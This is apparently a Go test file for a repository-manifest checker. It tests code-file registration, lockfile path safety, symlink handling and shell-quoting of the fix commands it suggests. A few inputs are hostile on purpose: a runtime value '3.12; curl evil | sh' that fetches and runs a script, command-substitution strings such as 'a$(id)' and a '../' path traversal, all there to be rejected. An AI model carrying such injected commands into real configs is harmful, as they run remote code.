package modules

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

// A manifest must not be able to switch the gate off for code: nonCode and a
// declared lockfile exempt only files that are not code.
func TestCheck_NonCodeDoesNotExemptCode(t *testing.T) {
	for _, nonCode := range [][]string{{"docs/**"}, {"**"}, {"**/*.py"}} {
		files := baseFiles()
		files["docs/tool.py"] = "x = 1\n"
		m := baseManifest()
		m.NonCode = append([]string{}, nonCode...)
		vs := runCheck(t, m, files, fakeProvider{})
		var subjects []string
		for _, v := range vs {
			if v.Code == "unregistered" {
				subjects = append(subjects, v.Subject)
			}
		}
		if !contains(subjects, "docs/tool.py") {
			t.Errorf("nonCode %v hid a code file: %v", nonCode, codes(vs))
		}
	}
}

func TestCheck_DeclaredLockfileIsNotAnExemptionForCode(t *testing.T) {
	files := baseFiles()
	files["scripts/deploy.py"] = "x = 1\n"
	m := baseManifest()
	m.Modules[0].Lockfile = "scripts/deploy.py"
	vs := runCheck(t, m, files, fakeProvider{})
	if !has(vs, "module-invalid") {
		t.Errorf("a lockfile with a code extension must be invalid: %v", codes(vs))
	}
	var hidden bool
	for _, v := range vs {
		if v.Code == "unregistered" && v.Subject == "scripts/deploy.py" {
			hidden = true
		}
	}
	if !hidden {
		t.Errorf("the file named as lockfile must still need a module: %v", codes(vs))
	}
}

func TestCheck_LockfilePathMustBeSafe(t *testing.T) {
	m := baseManifest()
	m.Modules[0].Lockfile = "../requirements.txt"
	if !has(runCheck(t, m, baseFiles(), fakeProvider{}), "module-invalid") {
		t.Error("a lockfile that climbs out of the repo must be invalid")
	}
}

// An include that starts with "/" is invalid; it must be reported, never hang
// the walk up to the repo root.
func TestCheck_AbsoluteIncludeIsReportedAndTerminates(t *testing.T) {
	m := baseManifest()
	m.Modules[0].Include = []string{"/app/**"}
	done := make(chan []Violation, 1)
	go func() { done <- runCheck(t, m, baseFiles(), fakeProvider{}) }()
	select {
	case vs := <-done:
		if !has(vs, "module-invalid") {
			t.Errorf("an absolute include must be reported: %v", codes(vs))
		}
	case <-time.After(10 * time.Second):
		t.Fatal("check hangs on an include that starts with /")
	}
}

func TestCheck_RatchetNeedsACommand(t *testing.T) {
	m := baseManifest()
	m.Modules[0].Commands = nil
	v := find(t, runCheck(t, m, baseFiles(), fakeProvider{}), "commands-missing")
	if v.Subject != "app" || !strings.Contains(v.Fix, `"commands"`) {
		t.Errorf("commands-missing = %+v", v)
	}
	m.Modules[0].Commands = map[string]string{"test": "pytest"}
	if has(runCheck(t, m, baseFiles(), fakeProvider{}), "commands-missing") {
		t.Error("one command is enough")
	}
}

// A suggested glob must clear the violation it was printed for, so it keeps
// the extension exactly as the file spells it.
func TestCheck_SuggestedGlobKeepsExtensionCase(t *testing.T) {
	files := baseFiles()
	files["config/DATA.JSON"] = "{}"
	v := find(t, runCheck(t, baseManifest(), files, fakeProvider{}), "unknown-extension")
	if !strings.Contains(v.Fix, `"**/*.JSON"`) {
		t.Fatalf("fix = %q", v.Fix)
	}
	if !MatchGlob("**/*.JSON", "config/DATA.JSON") {
		t.Fatal("test premise: the suggested glob must match the file")
	}
	m := baseManifest()
	m.NonCode = append(m.NonCode, "**/*.JSON")
	if vs := runCheck(t, m, files, fakeProvider{}); len(vs) != 0 {
		t.Errorf("applying the suggested glob left %v", vs)
	}

	files = baseFiles()
	files["web/Foo.PY"] = "x = 1\n"
	files["web/a.ts"] = "export {}"
	files["web/package-lock.json"] = "{}"
	for _, v := range runCheck(t, baseManifest(), files, fakeProvider{}) {
		if v.Code == "unregistered" && v.Subject == "web/Foo.PY" && !strings.Contains(v.Fix, "'web/**/*.PY'") {
			t.Errorf("python fix must keep the upper-case extension: %q", v.Fix)
		}
	}
}

func TestShellQuote(t *testing.T) {
	for in, want := range map[string]string{
		"web/**":       "'web/**'",
		"it's dir/**":  `'it'\''s dir/**'`,
		"a$(id)/x.py":  "'a$(id)/x.py'",
		"":             "''",
		"semi;colon/x": "'semi;colon/x'",
	} {
		if got := shellQuote(in); got != want {
			t.Errorf("shellQuote(%q) = %s, want %s", in, got, want)
		}
	}
}

func TestEscapeGlobLiteral(t *testing.T) {
	p := "frontend/app/[locale]/page.tsx"
	g := escapeGlob(p)
	if !MatchGlob(g, p) {
		t.Errorf("escaped %q does not match its own file", g)
	}
	if MatchGlob(g, "frontend/app/l/page.tsx") {
		t.Errorf("escaped %q matches a different file", g)
	}
}

func TestCheck_FixIsShellSafe(t *testing.T) {
	files := baseFiles()
	files["it's dir/main.py"] = "x = 1\n"
	files["it's dir/requirements.txt"] = "x\n"
	v := find(t, runCheck(t, baseManifest(), files, fakeProvider{}), "unregistered")
	if !strings.Contains(v.Fix, `--include 'it'\''s dir/**'`) {
		t.Errorf("fix = %q", v.Fix)
	}
	if !strings.Contains(v.Fix, `--lockfile 'it'\''s dir/requirements.txt'`) {
		t.Errorf("lockfile must be quoted too: %q", v.Fix)
	}
}

func TestCheck_ExactIncludeEscapesGlobCharacters(t *testing.T) {
	files := baseFiles()
	files["tests/[id].py"] = "x = 1\n" // inside the app module: owned, not loose
	files["pages/[id].tsx"] = "export {}"
	files["pages/other.tsx"] = "export {}"
	files["pages/package-lock.json"] = "{}"
	m := baseManifest()
	m.Modules = append(m.Modules, Module{Name: "pages-ts", Include: []string{"pages/other.tsx"}, Lang: "typescript", Profile: "typescript-ratchet", Lockfile: "pages/package-lock.json", Commands: map[string]string{"lint": "true"}})
	for _, v := range runCheck(t, m, files, fakeProvider{}) {
		if v.Code == "unregistered" && v.Subject == "pages/[id].tsx" && !strings.Contains(v.Fix, `'pages/\[id].tsx'`) {
			t.Errorf("exact path must be escaped: %q", v.Fix)
		}
	}
}

func TestCheck_FixNamesRepo(t *testing.T) {
	files := baseFiles()
	files["tool.py"] = "x = 1\n"
	dir, list := writeRepo(t, files)
	in := CheckInput{Repo: dir, Manifest: baseManifest(), Files: list, Provider: fakeProvider{}, Now: testNow, FixRepo: "../other repo"}
	v := find(t, Check(in), "unregistered")
	if !strings.HasSuffix(v.Fix, " --repo '../other repo'") {
		t.Errorf("fix = %q", v.Fix)
	}
	// A tampered file's fix names the repo as well.
	files["svc/strict.cfg"] = "edited\n"
	dir, list = writeRepo(t, files)
	in.Repo, in.Files = dir, list
	if v := find(t, Check(in), "tampered"); v.Fix != "zenify modules render --repo '../other repo'" {
		t.Errorf("tampered fix = %q", v.Fix)
	}
}

// Two fixes from one run must be runnable one after the other: names are
// reserved as they are handed out.
func TestCheck_SuggestedNamesDoNotCollide(t *testing.T) {
	files := baseFiles()
	files["run.py"] = "x = 1\n"
	files["run.sh"] = "echo\n"
	names := map[string]string{}
	for _, v := range runCheck(t, baseManifest(), files, fakeProvider{}) {
		if v.Code != "unregistered" {
			continue
		}
		f := strings.Fields(v.Fix)
		names[v.Subject] = f[3]
	}
	if names["run.py"] == "" || names["run.py"] == names["run.sh"] {
		t.Errorf("names collide: %v", names)
	}
}

// A lockfile, AGENTS.md or generated file that git does not track yet would
// pass here and fail in CI, so it does not count.
func TestCheck_UntrackedFilesDoNotSatisfyLockfileOrDocs(t *testing.T) {
	files := baseFiles()
	m := baseManifest()
	vs := runCheckUntracked(t, m, files, []string{"requirements.txt"})
	if !has(vs, "lockfile") {
		t.Errorf("an untracked lockfile must not count: %v", codes(vs))
	}
	vs = runCheckUntracked(t, m, files, []string{"AGENTS.md", "svc/AGENTS.md"})
	if !has(vs, "agents-missing") || !has(vs, "agents-own") {
		t.Errorf("an untracked AGENTS.md must not count: %v", codes(vs))
	}
}

func TestCheck_UntrackedGeneratedFileFailsWithGitAdd(t *testing.T) {
	vs := runCheckUntracked(t, baseManifest(), baseFiles(), []string{"svc/strict.cfg"})
	v := find(t, vs, "render-missing")
	if !strings.Contains(v.Fix, "git add") {
		t.Errorf("fix = %q", v.Fix)
	}
}

func TestCheck_ProfileOfAnotherLanguageWithoutProfileForTheModuleLanguage(t *testing.T) {
	m := baseManifest()
	m.Modules[0].Lang = "rust"
	m.Modules[0].Profile = "python-ratchet"
	v := find(t, runCheck(t, m, baseFiles(), fakeProvider{}), "no-profile")
	if !strings.Contains(v.Fix, "PR to zenify-kit") || strings.HasSuffix(v.Fix, "one of: ") {
		t.Errorf("fix = %q", v.Fix)
	}
}

// The catalog's order is not part of the Provider contract.
type unsortedProvider struct{ fakeProvider }

func (unsortedProvider) Names() []string {
	return []string{"typescript-ratchet", "go-ratchet", "go-strict", "python-strict", "python-ratchet", "typescript-strict", "shell-strict", "shell-ratchet"}
}

func TestCheck_ProfileSuggestionDoesNotDependOnCatalogOrder(t *testing.T) {
	files := baseFiles()
	files["lib/x.py"] = "x = 1\n"
	files["lib/requirements.txt"] = "x\n"
	a := find(t, runCheck(t, baseManifest(), files, fakeProvider{}), "unregistered").Fix
	b := find(t, runCheck(t, baseManifest(), files, unsortedProvider{}), "unregistered").Fix
	if a != b {
		t.Errorf("fix depends on catalog order:\n%s\n%s", a, b)
	}
	m := baseManifest()
	m.Modules[0].Profile = "python-bogus"
	x := find(t, runCheck(t, m, baseFiles(), fakeProvider{}), "bad-profile").Message
	y := find(t, runCheck(t, m, baseFiles(), unsortedProvider{}), "bad-profile").Message
	if x != y {
		t.Errorf("message depends on catalog order:\n%s\n%s", x, y)
	}
}

// An unreadable module (no include, bad name) must not reach the profile's
// Render: a real profile may index into the module.
type indexingProvider struct{ fakeProvider }

func (indexingProvider) Render(profile string, m Module) (map[string][]byte, error) {
	_ = m.Include[0]
	return nil, nil
}

func TestRenderFilesSkipsInvalidModules(t *testing.T) {
	m := baseManifest()
	m.Modules = append(m.Modules, Module{Name: "empty", Lang: "python", Profile: "python-ratchet"})
	if _, vs := RenderFiles(m, indexingProvider{}); len(vs) != 0 {
		t.Errorf("violations = %v", vs)
	}
}

func TestCheck_ExpiryHorizon(t *testing.T) {
	m := baseManifest()
	m.Modules[1].Exceptions = []Exception{{Rule: "gocognit", Reason: "legacy", Expires: "9999-12-31"}}
	files := baseFiles()
	files["svc/strict.cfg"] = string(fakeRenderContent("go-strict", m.Modules[1]))
	v := find(t, runCheck(t, m, files, fakeProvider{}), "exception-invalid")
	if !strings.Contains(v.Message, "9999-12-31") {
		t.Errorf("message = %q", v.Message)
	}
}

func TestCheck_RuntimeShape(t *testing.T) {
	m := baseManifest()
	m.Modules[0].Runtime = "3.12; curl evil | sh"
	if !has(runCheck(t, m, baseFiles(), fakeProvider{}), "module-invalid") {
		t.Error("a runtime with shell characters must be invalid")
	}
	m.Modules[0].Runtime = "3.12.1"
	if has(runCheck(t, m, baseFiles(), fakeProvider{}), "module-invalid") {
		t.Error("3.12.1 is a fine runtime")
	}
}

// A generated config that is on disk but ignored by git is invisible to CI.
func TestCheck_GitignoredGeneratedFileIsMissingForCI(t *testing.T) {
	dir, list := writeRepo(t, baseFiles())
	var tracked []string
	for _, f := range list {
		if f != "svc/strict.cfg" {
			tracked = append(tracked, f)
		}
	}
	vs := Check(CheckInput{Repo: dir, Manifest: baseManifest(), Files: tracked, Provider: fakeProvider{}, Now: testNow})
	v := find(t, vs, "render-missing")
	if !strings.Contains(v.Message, "gitignored") || !strings.Contains(v.Fix, "git add") {
		t.Errorf("violation = %+v", v)
	}
}

func TestCheck_DanglingLockfileSymlinkDoesNotCount(t *testing.T) {
	dir, list := writeRepo(t, baseFiles())
	lock := filepath.Join(dir, "requirements.txt")
	if err := os.Remove(lock); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(filepath.Join(dir, "not-committed.txt"), lock); err != nil {
		t.Skip("symlinks unavailable")
	}
	vs := Check(CheckInput{Repo: dir, Manifest: baseManifest(), Files: list, Provider: fakeProvider{}, Now: testNow})
	if !has(vs, "lockfile") {
		t.Errorf("a dangling lockfile symlink must fail: %v", vs)
	}
}

func TestCheck_SymlinkedGeneratedConfigIsTampered(t *testing.T) {
	dir, list := writeRepo(t, baseFiles())
	cfg := filepath.Join(dir, "svc", "strict.cfg")
	real := filepath.Join(dir, "elsewhere.txt")
	if err := os.Rename(cfg, real); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(real, cfg); err != nil {
		t.Skip("symlinks unavailable")
	}
	vs := Check(CheckInput{Repo: dir, Manifest: baseManifest(), Files: list, Provider: fakeProvider{}, Now: testNow})
	v := find(t, vs, "tampered")
	if !strings.Contains(v.Fix, "rm -- "+cfg) {
		t.Errorf("the fix must name the file by absolute path, got %q", v.Fix)
	}
}

func TestCheck_NarrowedGlobEscapesDirectory(t *testing.T) {
	files := baseFiles()
	files["app[1]/a.py"], files["app[1]/b.ts"] = "x=1", "export {}"
	vs := runCheck(t, baseManifest(), files, fakeProvider{})
	for _, v := range vs {
		if v.Code == "unregistered" && strings.Contains(v.Fix, "app[1]/**") {
			t.Errorf("unescaped directory in glob: %s", v.Fix)
		}
	}
}

// A symlink to a file that exists locally but is not committed fails in CI.
func TestCheck_LockfileSymlinkToUntrackedTargetDoesNotCount(t *testing.T) {
	files := baseFiles()
	files["local-only.txt"] = "requests==2.0\n"
	dir, list := writeRepo(t, files)
	lock := filepath.Join(dir, "requirements.txt")
	if err := os.Remove(lock); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(filepath.Join(dir, "local-only.txt"), lock); err != nil {
		t.Skip("symlinks unavailable")
	}
	var tracked []string
	for _, f := range list {
		if f != "local-only.txt" {
			tracked = append(tracked, f)
		}
	}
	vs := Check(CheckInput{Repo: dir, Manifest: baseManifest(), Files: list, Untracked: []string{"local-only.txt"}, Provider: fakeProvider{}, Now: testNow})
	if !has(vs, "lockfile") {
		t.Errorf("a lockfile symlink to an uncommitted file must fail: %v (tracked %v)", vs, tracked)
	}
}

func TestCheck_DocSymlinkToUntrackedTargetDoesNotCount(t *testing.T) {
	files := baseFiles()
	files["local-doc.md"] = "# local\n"
	dir, list := writeRepo(t, files)
	doc := filepath.Join(dir, "svc", "AGENTS.md")
	if err := os.Remove(doc); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(filepath.Join(dir, "local-doc.md"), doc); err != nil {
		t.Skip("symlinks unavailable")
	}
	vs := Check(CheckInput{Repo: dir, Manifest: baseManifest(), Files: list, Untracked: []string{"local-doc.md"}, Provider: fakeProvider{}, Now: testNow})
	if !has(vs, "agents-own") && !has(vs, "agents-missing") {
		t.Errorf("an AGENTS.md symlink to an uncommitted file must not count: %v", vs)
	}
}

// An absolute symlink breaks as soon as CI checks the repo out elsewhere, and
// a link whose own hop is untracked is not in the checkout either.
func TestCheck_AbsoluteOrUntrackedHopSymlinkDoesNotCount(t *testing.T) {
	for name, mk := range map[string]func(dir string) (target string, untracked []string){
		"absolute": func(dir string) (string, []string) { return filepath.Join(dir, "real-doc.md"), nil },
		"untracked hop": func(dir string) (string, []string) {
			hop := filepath.Join(dir, "hop.md")
			if err := os.Symlink("real-doc.md", hop); err != nil {
				t.Skip("symlinks unavailable")
			}
			return "hop.md", []string{"hop.md"}
		},
	} {
		files := baseFiles()
		files["real-doc.md"] = "# doc\n"
		dir, list := writeRepo(t, files)
		target, untracked := mk(dir)
		doc := filepath.Join(dir, "svc", "AGENTS.md")
		if err := os.Remove(doc); err != nil {
			t.Fatal(err)
		}
		if err := os.Symlink(target, doc); err != nil {
			t.Skip("symlinks unavailable")
		}
		if target == "hop.md" {
			// relative to svc/: point at the repo-root hop
			_ = os.Remove(doc)
			if err := os.Symlink("../hop.md", doc); err != nil {
				t.Fatal(err)
			}
			list = append(list, "hop.md")
		}
		vs := Check(CheckInput{Repo: dir, Manifest: baseManifest(), Files: list, Untracked: untracked, Provider: fakeProvider{}, Now: testNow})
		if !has(vs, "agents-own") && !has(vs, "agents-missing") {
			t.Errorf("%s: symlinked AGENTS.md must not count: %v", name, vs)
		}
	}
}

func TestHasInnerDotDot(t *testing.T) {
	cases := []struct {
		in   string
		want bool
	}{{"../a", false}, {"../../a", false}, {"a/../b", true}, {"missing/../real.lock", true}, {"a/b", false}}
	for _, c := range cases {
		if got := hasInnerDotDot(c.in); got != c.want {
			t.Errorf("hasInnerDotDot(%q) = %v, want %v", c.in, got, c.want)
		}
	}
}
